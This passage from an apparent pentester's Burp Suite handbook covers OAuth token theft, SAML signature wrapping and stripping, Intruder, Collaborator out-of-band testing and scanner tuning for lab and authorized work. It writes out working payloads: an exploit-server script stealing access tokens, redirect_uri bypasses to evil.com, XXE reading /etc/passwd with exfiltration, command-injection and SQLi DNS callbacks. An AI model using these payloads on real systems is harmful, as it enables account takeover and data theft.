<iframe src="https://oauth-SERVER.net/auth?client_id=...&redirect_uri=https://YOUR-EXPLOIT-SERVER.net&response_type=code..."></iframe>
```
  3. Steal the code from your access logs; navigate to the callback on the
     lab domain with the stolen code:
     https://LAB-ID.net/oauth-callback?code=STOLEN-CODE — logged in as
     the victim.
  Full bypass list — test each as redirect_uri and watch for a 302 whose
  Location contains code=:
```text
https://evil.com
https://app.example.com.evil.com/callback
https://app.example.com@evil.com/callback
https://app.example.com/callback/../../../evil.com
https://app.example.com/callback?next=https://evil.com
https://app.example.com/callback#https://evil.com
https://app.example.com/callback%23evil.com
https://app.example.com/callback/../../evil
https://APP.EXAMPLE.COM/callback
https://app.example.com/Callback
https://app.example.com/callback/
https://app.example.com/callback?
http://app.example.com/callback
https://app.example.com:443/callback
https://app.example.com:8443/callback
https://app.example.com/callback/.evil.com
https://app.example.com/callbackevil
javascript://app.example.com/callback%0aalert(1)
```
  Confirmation rule: a redirect that returns 200/302 is NOT a hit by
  itself — confirm the code/token actually lands on your server, exchange
  it, and call a protected endpoint (e.g. /me) to prove the token works.

Stealing OAuth access tokens via an open redirect (chained):
  Two flaws chained — the provider allows ../ in redirect_uri, and the
  client has an open redirect.
  1. In Repeater, test the GET /auth?client_id=[...] request: an external
     domain as redirect_uri is rejected (whitelist), but appending
     characters works, including /../.
  2. Confirm traversal: change redirect_uri to
     https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post?postId=1
     — you land on the blog post with your access token in the URL fragment.
  3. Audit other pages: the path parameter on /post/next is an open
     redirect — even absolute URLs work.
  4. Malicious URL combining both:
```text
https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit&response_type=token&nonce=399721827&scope=openid%20profile%20email
```
  5. Exploit-server script to steal the fragment (tokens are in #, so
     JavaScript must extract them):
```html
<script>
window.location = '/?'+document.location.hash.substr(1)
</script>
```
  6. Store the exploit, visit the malicious URL, check the exploit-server
     access log for GET /?access_token=[...].
  7. Use the stolen token as Authorization: Bearer to fetch the admin's
     API key from /me.

PKCE bypass:
```python
code_verifier = secrets.token_urlsafe(64)[:128]
code_challenge = base64.urlsafe_b64encode(hashlib.sha256(code_verifier.encode()).digest()).decode().rstrip('=')
```
  Test 1: authorization request WITHOUT code_challenge — if a code is
  issued (302 with code=), PKCE is not required.
  Test 2: token exchange WITHOUT code_verifier:
```http
POST /token
grant_type=authorization_code&code=<captured>&redirect_uri=...&client_id=...
```
  200 = PKCE not enforced.
  Test 3: exchange with a WRONG code_verifier — 200 = validation broken.
  Test 4: downgrade code_challenge_method from S256 to plain
  (challenge = verifier itself) — accepted = vulnerable to interception.

Scope escalation, token reuse, code replay, implicit flow:
  Scope escalation: request openid profile email admin, write:users,
  delete:*, admin:full, * — a 302 with code= means the scope was granted.
  Token reuse across clients: use client A's token on client B's API —
  200 = audience not validated.
  Refresh token: use it with a different client_id — 200 = not bound to
  the client.
  Code replay: exchange the same authorization code 3 times — a 200 on
  attempt 2 or 3 = code is not single-use.
  Implicit flow: response_type=token — a 302 with access_token in the
  fragment = implicit flow enabled (deprecated/insecure per OAuth 2.1).
  Token leakage: check whether tokens appear in URL query params, server
  logs, or leak via Referer when the callback page loads external
  resources.
```

## 22. SAML testing with Burp

```
Capture and decode:
  1. Log in via SSO with Burp on; grab the ACS POST
     (POST /users/saml/auth, /saml/acs, /sso/saml…).
     It carries SAMLResponse (base64, sometimes deflated) + RelayState.
  2. Decode:
```bash
echo 'BASE64_SAMLRESPONSE' | base64 -d | xmllint --format -
```
     POST binding = raw base64, no compression; redirect binding = raw
     DEFLATE, not gzip.
  3. Locate: where the <Signature> sits, what its Reference URI="#..."
     covers, and which node the SP actually reads for NameID.

XML Signature Wrapping (XSW) — the core attack:
  The SP validates one node but consumes a different one. Pre-auth
  account takeover of any user, including admins.
  Method: prepend an unsigned, attacker-controlled assertion; the parser
  hands the SP index [0] (yours) while the signature still validates on
  the original element further down:
```xml
<!-- BEFORE: valid assertion -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>
<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>
  </saml:Assertion>
  <!-- ...original signed assertion follows... -->
</saml:Response>
```
  8 XSW variants exist (#1 new root element with signature; #2 detached
  signature; #3 evil assertion at same level; #4 original assertion as
  child of the evil one; #5 copied assertion envelopes the signature;
  #6 nested envelopes; #7 Extensions element carrying the copied
  assertion — defeats schema validation in OpenSAML; #8 another lax element).
  Tool: Burp extension SAML Raider parses the request, applies any XSW
  attack, and launches it — no hand-editing XML in Repeater.

Signature stripping (exclusion):
```bash
echo "BASE64" | base64 -d | xmllint --format - > saml.xml
# 1. Delete the entire <Signature> element
# 2. Change NameID to admin@company.com
# 3. Re-encode: base64 -w0 saml.xml
# 4. Submit — if the server doesn't verify signature presence = admin account takeover
```
  In SAML Raider: intercept the SAMLResponse → click Remove Signatures
  (removes ALL Signature elements) → forward. If the SP accepts,
  signature validation is fail-open.

Comment injection in NameID:
```xml
admin<!---->@victim.com
admin@victim.com<!---->.evil
```
  XML canonicalization strips comments during signature validation, but
  text extraction returns only a substring. Register as admin1, then
  submit as admin<!---->1 — some parsers see admin.
  Known CVEs: CVE-2017-11428 (Ruby-SAML/OneLogin), CVE-2016-5697.

Certificate faking / trust embedded key:
  1. Intercept the SAMLResponse; send its certificate to SAML Raider Certs.
  2. Select the imported cert → Save and Self-Sign (creates a self-signed clone).
  3. Back in Proxy, select the new cert from the XML Signature dropdown;
     remove existing signatures; (Re-)Sign Message or (Re-)Sign Assertion.
  4. Forward — success means the SP accepts messages signed by your
     self-signed cert.
  Variant: some SPs trust the certificate embedded in the response itself
  — generate your own key/cert, import into SAML Raider, tamper, re-sign:
```bash
openssl req -nodes -new -x509 -keyout key.pem -out cert.pem
```
  Known key: some IdP libraries ship a default private key — fingerprint
  the framework, search for the library's default key, import it into
  SAML Raider, re-sign.

Token Recipient Confusion / replay / XXE / XSLT:
  Recipient confusion: intercept a SAMLResponse meant for SP-Legit and
  POST it to SP-Target (same IdP trusted by both). If SP-Target accepts
  the Assertion, you get the same account there. Check the Recipient
  field in SubjectConfirmationData.
  Replay: submit the same Assertion twice within its validity window;
  check clock-skew tolerance.
  XXE: SAML Responses are deflated+base64 XML — inject a DOCTYPE with
  <!ENTITY file SYSTEM "file:///etc/passwd"> (SAML Raider can generate
  the XXE PoC).
  XSLT injection: XSLT transforms run BEFORE signature verification — a
  self-signed/invalid signature is enough. Payload places
  unparsed-text('/etc/passwd') inside a <ds:Transform> stylesheet and
  exfiltrates via unparsed-text($exploitUrl).
  RelayState: test for CRLF/XSS via RelayState reflected without encoding.
  New (Dec 2025): PortSwigger research "The Fragile Lock" documents parser
  differentials (libxml2 vs Xerces vs MSXML vs .NET disagreeing on comment
  boundaries and canonicalization) and multi-signature confusion —
  re-encode the same assertion with formatting variations (whitespace,
  CDATA) and check whether any variation yields a different NameID than signed.
```

## 23. Advanced Intruder

Burp's fuzzer. Power comes not from speed but from payload transformation + result analysis. Pro has no throttling.

```
Payload types:
  Simple list       pasted/loaded items — wordlists, IDs, filenames
  Runtime file      reads a file line-by-line at run time — very large
                    lists (avoids loading all into memory)
  Numbers           numeric range, step, format — sequential IDs 1000–1100;
                    2FA codes 0000–9999 (zero-padded, 4 digits)
  Null payloads     empty payloads, n times — repeating a request
                    (rate-limit / timing tests)
  Brute forcer      all strings from a charset up to a length — short codes
  Character substitution  all permutations of char replacements — filter bypass
  Recursive grep    values taken from earlier responses — multi-step flows,
                    CSRF tokens
  Extension-generated  values from an extension — custom logic
  Pro tip: use Runtime file for very large wordlists; Simple list loads
  everything into memory. Pro's built-in lists are available via
  "Add from list".

Payload processing rules (applied in order, before sending):
  Add prefix / Add suffix · Match/Replace (regex) · Encode/Decode
  (URL, HTML, Base64) · Hash (MD5/SHA digest of the payload) ·
  Skip if matches regex · Reverse substring · Invoke Burp extension.
  Example: fuzzing SQLi — add a rule to URL-encode payloads so requests
  stay well-formed; testing a hashed parameter — hash each payload first.

Payload encoding:
  Per-position URL-encoding toggles. DISABLE URL-encoding when testing
  path delimiters (cache deception) or raw smuggling bytes — otherwise
  Burp encodes ; to %3B and the test is meaningless.

Grep – Match / Grep – Extract (set BEFORE the attack, in Settings):
  Grep – Match: strings/regex that flag interesting responses
  (e.g. error:, warning:, sql, exception, stack trace for errors;
  admin, root, password for success). Intruder adds a tick column
  per response.
  Grep – Extract: define a region (regex or selected text) and Intruder
  adds a column showing that region's text per response — read a
  username/balance/error code/counter straight from the results table.
  Recursive grep payload type (or session-handling rules) carries a CSRF
  token from one response into the next request.

Attack types:
  Sniper (one position, one list — the default) · Battering ram (same list
  across all positions at once — e.g. a token in header + body) ·
  Pitchfork (multiple lists, one row at a time — username + password
  together) · Cluster bomb (every combination — small sets only, always
  with a resource pool limit).

Resource pools & noise reduction:
  Intruder → Resource pool tab: limit concurrent requests (e.g. 50–100/sec
  normally; 1 concurrent when the app locks accounts; 10 when it does not).
  A well-configured attack generates less noise: correct attack type +
  processing rules + Grep Match set in advance.

Result analysis:
  1. Sort by Length then Status code — the odd ones out are the findings.
  2. Filter bar: && length > 1500, status == 500, status == 302
     (a 302 after login = success; 200 + error text = failure).
  3. Columns that matter: Status (different handling) · Length
     (different content) · Response time (different code path — DB lookup,
     slow hash) · Grep match (success word) · Grep extract (the value itself).
```

## 24. Advanced Collaborator (OAST)

PortSwigger's out-of-band application security testing service (Pro only). Burp plants a unique subdomain in a payload; if the target ever resolves or connects to it, the interaction is recorded — proving blind SSRF, blind SQLi, blind XXE, blind XSS, blind RCE without any visible response.

```
How it works:
  Public server hands out *.oastify.com subdomains (legacy
  *.burpcollaborator.net). Services: DNS that answers ANY lookup with its
  own IP; HTTP/HTTPS with a valid CA-signed wildcard TLS cert (so
  TLS-validating clients still connect); SMTP/SMTPS. Flow: embed
  interaction ID → target resolves/connects → Collaborator records →
  Burp polls roughly every 60 s and correlates the ID back to the payload.
  Execution is often async — interactions can arrive minutes after the
  request. Poll now forces an immediate check.

Driving it manually:
  1. Collaborator tab → Copy to clipboard (mints a fresh xxxx.oastify.com).
  2. Plant it in the sink (Repeater/Intruder) — or right-click selected
     text → Insert Collaborator payload.
  3. Poll now if nothing shows; drill into each DNS query / HTTP request
     to read exfiltrated data.
  4. Sanity-check first with Run health check (Project options → Misc)
     before blaming the payload.

Payload patterns:
  Blind SQLi (Oracle):  EXTRACTVALUE(xmltype('<?xml …<!DOCTYPE root
    [<!ENTITY % x SYSTEM "http://COLLAB">'), '/l')
  Blind XXE (detect):   <!ENTITY xxe SYSTEM "http://COLLAB"> then &xxe;
  Blind XXE (exfil):   External DTD: <!ENTITY % file SYSTEM
    "file:///etc/hostname"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM
    'http://COLLAB/?x=%file;'>">%eval;%exfil;
  Blind SSRF via headers: Referer: http://COLLAB
  Blind OS command injection: email=test@test.com||nslookup x.COLLAB||
  Blind SQLi DNS exfil (MySQL): ... AND (SELECT LOAD_FILE('\\\\COLLAB\\x'))
  Blind SQLi DNS exfil (MSSQL): ...; EXEC master..xp_dirtree '\\COLLAB\x'
  Deserialization → RCE proof: ysoserial gadget running nslookup COLLAB
  Blind XSS: "><img src=x onerror=this.src='https://COLLAB/x'>
    in stored fields

Triage — what a callback does and doesn't prove:
  Where to plant it: anything fetched/rendered/processed asynchronously —
  URL import, image-URL processing, PDF/XML processing, file conversion,
  support forms read by staff, webhook config, email processing (SMTP),
  search/filter params (OOB SQLi).
  Read the protocol: DNS only means something resolved the name (could be
  a scanner, proxy, or mail gateway in the chain). An HTTP(S) hit carries
  method + headers showing a real fetch — stronger evidence. SMTP points
  to mail handling. A DNS hit with no HTTP follow-up is weaker evidence.
  Not every interaction is a vuln: legitimate fetchers and third-party
  services also callback. Validate: one fresh payload per input, record
  request + timestamp, poll, inspect, repeat with a new payload,
  correlate with the app's processing, then establish actual impact.
  When nothing arrives: outbound DNS/HTTP blocked by firewall/proxy;
  WAF/DNS filtering of known Collaborator domains; async jobs that run
  later; public-server degradation; input never reaching the sink.
  A private server helps with restricted networks and data ownership.

Private Collaborator server:
  No license key needed — it ships inside the Burp Pro executable.
  Default listeners: DNS (UDP 53), HTTP (80), HTTPS (443), SMTP (25, 587),
  SMTPS (465). It must be authoritative for its domain via DNS delegation.
  Configure in Project → Collaborator (older UI: Project options → Misc
  → Burp Collaborator server → Use private server). Docker deployment:
```bash
docker run -d --name burp-collaborator -p 53:53/udp -p 53:53/tcp \
  -p 80:80 -p 443:443 -p 25:25 -p 587:587 -p 465:465 \
  portswigger/burp-collaborator-server
```
  Generate config: java -jar burp-collaborator-server.jar
  --collaborator-server --help. Settings live in a JSON config
  (serverDomain, eventCapture, polling). Since Burp 2026.11.1/11.2, set
  interactionRetention to 1–999 days or "unlimited"; default is 14 days
  for interactions not yet retrieved (the server can still drop them under
  memory pressure). Limit inbound access to the apps under test and their
  DNS servers, and run as a non-root user.
  Never use the public server for client work — interaction data passes
  through PortSwigger's infrastructure.

Programmatic use:
  BCheck: {generate_collaborator_address()} mints a fresh ID per request;
  branch on if http interactions then / if dns interactions then.
  Montoya API: api.collaborator() returns a CollaboratorClient; persist
  its SecretKey in api.persistence().extensionData() so the client
  survives extension reloads; poll with getAllInteractions().
  MCP Server BApp: exposes "generate and poll Collaborator payloads" as
  MCP tools (Pro only).
  Extensions built on it: Collaborator Everywhere (injects payloads into
  Referer, X-Forwarded-For etc. across in-scope traffic — noisy, turn on
  after crawling), Taborator (own tab for manual hunting), Burp Bounty
  (custom scan rules with Collaborator for blind RCE).

Limitations:
  Pro only — no Collaborator in the free edition. No clean bulk export of
  interactions (at hundreds/thousands of events you sift by hand; one
  workaround polls the collector directly). Third-party data path unless
  self-hosted. Alternatives: interactsh, ngocok (Go, ngrok-backed).
```

## 25. Session handling and macros, hands-on

```
Record a macro:
  Proxy → HTTP history, select the login requests in order, GET of the
  login page first, then POST with credentials, then the redirect.
  Right click → "Create macro". Name it login.

Use the macro in Scanner:
  Scan configuration → Application login → "Use recorded login sequence",
  choose the macro. Now the Scanner re-logs in whenever the session dies,
  and a scan never silently runs logged out.

Session handling rule:
  Settings → Sessions → Session handling rules → Add. Rule actions:
  "Check session is valid", with a check that looks for a logged-in
  marker in the response, for example the text Log out or My account.
  If the marker is gone, the rule runs the login macro and retries the
  request. Scope the rule to the tools I am using: Scanner, Intruder,
  Repeater.

CSRF tokens:
  The macro fetches a fresh token from the login page, extracts it with a
  regex, and the session handling rule puts it into every request that
  needs it. I never copy a CSRF token by hand into a test, because it
  expires and the test fails for the wrong reason.

Cookie jar:
  Project options → Sessions, cookie jar is per project. I never mix
  cookies between projects, or between the test browser and the proxy.
  A cookie from another test is a false result waiting to happen.

APIs:
  For bearer tokens I use platform authentication, or a macro that calls
  the login endpoint and extracts the token. JWTs I decode by hand in
  Decoder when I need to see what is inside them.
```

## 26. Scanner, hands-on: crawl and audit tuning

```
Crawl first, then audit. Start "Crawl and Audit", choose the target, and
before starting, open the scan configuration. Record the login sequence
as a macro first, so the crawl sees the logged-in application.

Crawl configuration:
  Set the maximum link depth to 5 for a small application, 3 for a large
  one. Turn on "Crawl forms" and "Crawl JavaScript". Check the site map
  after the crawl and look for what is missing: an old /admin path, an
  API under /api/v1/ the front end calls but never shows, a page the menu
  never links to. Hidden branches are usually where the findings live.

Audit configuration:
  Set insertion points per target. A JSON API needs URL, body, and JSON
  insertion points. An old PHP application needs URL, body, headers, and
  cookies. I turn off checks that cannot apply and turn up the ones that
  can. Fewer, sharper checks beat a long noisy list.

Import the API definition:
  If the application has an OpenAPI or Swagger definition, import it in
  the scan configuration so the Scanner covers endpoints the UI never
  shows. Modern applications hide half their attack surface behind APIs.

Read the results like a researcher:
  Every finding gets confirmed by hand in Repeater. I take the exact
  request the Scanner flagged, replay it, change the payload, and watch
  what the server actually does. A finding I cannot reproduce is not a
  finding. I mark false positives and record why, so nobody re-tests the
  same dead end.

Check what the Scanner did not test:
  It does not understand business logic: it will not notice that changing
  an order ID shows someone else's order, or that a discount code can be
  reused forever. Those are the findings that matter, and only a human
  finds them.
```

## 27. Repeater, Decoder, Comparer, Sequencer, hands-on

```
Repeater:
  Intruder is for volume, Repeater is for thinking. I take a Scanner
  finding into Repeater and replay it by hand. Change one character of
  the payload, watch the response change. Send group fires several
  variants at once and compares them side by side. I save interesting
  requests to the Organizer with a note on what I was testing.

Decoder:
  I decode JWTs here to see the claims inside, then test what happens
  when I change a claim and re-sign, or remove the signature entirely.
  I also decode base64 blobs, URL-encoded parameters, and hashes I find
  in responses, before I decide what they are. Smart decode guesses the
  encoding for me.

Comparer:
  When two responses should be identical but are not, Comparer shows me
  exactly where they differ, words, bytes, or both. I use it on responses
  to the same request with different roles, different IDs, or different
  tokens. One differing line is often the finding.

Sequencer:
  I test session tokens and CSRF tokens for randomness here. Send a token
  request to Sequencer, start live capture, collect at least 100 tokens,
  run the analysis, and look at the effective entropy. A token that is
  predictable is a vulnerability, and Sequencer is how I prove it instead
  of guessing.
```

## 28. Things I got wrong early

- I trusted the Scanner's clean result. The scan had lost its session on the second page and tested nothing after that. Now I check the login state in the scan log before I believe a clean result.
- I ran a Cluster bomb with no resource pool and took the test environment down. Now every Intruder run has a pool limit.
- I treated Collaborator hits as proof without checking what actually happened. A DNS hit proves the server resolved the name, not that it fetched the URL. I confirm with the interaction details before I write it up.
- I scanned without tuning insertion points and waited hours for results full of noise. Now I tune first, scan second.
- I believed the protocol column in the proxy history. Burp labels traffic by port, so anything on port 443 shows as TLS even when it is not. I check the handshake before I believe the label.

## Sources I learned from

- James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn", PortSwigger Research — portswigger.net/research
- James Kettle, "Smashing the state machine: the true potential of web race conditions", PortSwigger Research — portswigger.net/research/smashing-the-state-machine
- James Kettle, "Practical Web Cache Poisoning", "Web Cache Entanglement", PortSwigger Research
- PortSwigger Web Security Academy — portswigger.net/web-security (request smuggling, race conditions, web cache deception, JWT, OAuth, WebSockets, GraphQL labs)
- HackTricks — GraphQL, JWT, SAML, gRPC-Web, rate-limit bypass
- ret0x2A, "Burp scan checks. Creating BCheck templates", HackMag — hackmag.com/coding/burp-bchecks
- wiki.appsec.fyi — Burp Collaborator
- PortSwigger, "Writing your first Burp Suite extension" — portswigger.com/burp/documentation
- TCM Security, "Burp Extension Dev Part 1" — tcm-sec.com
- marduc812, "Create a Burp Suite Extension Using the new Montoya API"
- Dana Epp, "A Step-by-Step Guide to Writing Extensions for API Pentesting in BurpSuite" — danaepp.com
- Foregenix, "Testing Problematic Authorisation Tokens With Burp"
- SecurityCipher, "Hacking GraphQL APIs in 2026" — securitycipher.com
- Cobalt, "Pentester Insights: Deep Dive in Web Cache Poisoning Attacks" — cobalt.io
- Undercode Testing — Auth Analyzer, Burp Intruder result analysis, private Collaborator
- YesWeHack, "PimpMyBurp #10: Hackvertor"
- ybugs.me, "Mastering OAuth Attacks: A Deep Dive into PortSwigger Labs"
- Hackers Manifest, "gRPC Pentesting" — hackersmanifest.com
- BreachLine, "JWT Attack Chains for Security Teams"
